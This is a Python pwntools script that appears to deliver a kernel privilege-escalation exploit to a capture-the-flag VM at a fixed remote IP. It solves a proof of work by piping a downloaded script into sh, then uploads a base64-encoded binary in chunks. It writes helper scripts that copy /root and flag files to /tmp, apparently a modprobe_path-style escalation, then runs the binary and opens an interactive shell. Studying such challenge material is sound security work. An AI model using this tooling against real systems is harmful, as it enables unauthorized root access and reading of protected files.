#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re
import sys

LOCAL = len(sys.argv) > 1 and sys.argv[1] == 'local'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    if LOCAL:
        context.log_level = 'info'
        io = process(['qemu-system-x86_64',
            '-m', '128M', '-smp', '1', '-cpu', 'qemu64,+smep,+smap',
            '-kernel', 'bzImage', '-initrd', 'initramfs.cpio.gz',
            '-nographic', '-monitor', '/dev/null', '-no-reboot',
            '-append', 'console=ttyS0 quiet kaslr panic=0 oops=panic'
        ])
        print("[*] Booting...")
        io.recvuntil(b"buildroot login:", timeout=60)
    else:
        io = remote(HOST, PORT)
        data_recv = io.recvuntil(b"solution:", timeout=60).decode()
        sol = solve_pow(data_recv)
        if not sol:
            print("[-] PoW fail")
            return
        io.sendline(sol.encode())
        print("[*] Waiting boot...")
        io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    # Disable echo to speed up upload
    print("[*] Disabling echo...")
    io.sendline(b"stty -echo")
    time.sleep(0.5)
    try: io.recv(timeout=0.5)
    except: pass

    print("[*] Creating helper scripts...")
    io.sendline(b"echo '#!/bin/sh' > /tmp/x")
    time.sleep(0.2)
    io.sendline(b"echo 'cat /root/* /flag* /home/*/flag* 2>/dev/null > /tmp/f' >> /tmp/x")
    time.sleep(0.2)
    io.sendline(b"chmod +x /tmp/x")
    time.sleep(0.2)
    io.sendline(b"printf '\\xff\\xff\\xff\\xff' > /tmp/p")
    time.sleep(0.2)
    io.sendline(b"chmod +x /tmp/p")
    time.sleep(0.2)

    print("[*] Uploading exploit...")
    io.sendline(b"rm -f /tmp/e.b64 /tmp/e")
    time.sleep(0.2)

    # Upload in chunks using printf - with faster pace since echo is disabled
    chunk_size = 600
    chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]

    for i, chunk in enumerate(chunks):
        cmd = f"printf '%s' '{chunk}'>>/tmp/e.b64"
        io.sendline(cmd.encode())
        time.sleep(0.01)

    time.sleep(2)
    print(f"[*] Upload done ({len(chunks)} chunks)")

    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e")
    time.sleep(2)

    # Re-enable echo
    io.sendline(b"stty echo")
    time.sleep(0.3)

    io.sendline(b"echo VERIFY")
    time.sleep(0.5)
    try:
        out = io.recvuntil(b"VERIFY", timeout=5)
        print("Verified!")
    except:
        print("Warning: no verify response")

    io.sendline(b"ls -la /tmp/e")
    time.sleep(0.5)
    try:
        out = io.recv(timeout=2)
        print(out.decode(errors='ignore'))
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

    # Wait for output
    time.sleep(5)

    io.interactive()

if __name__ == "__main__":
    main()
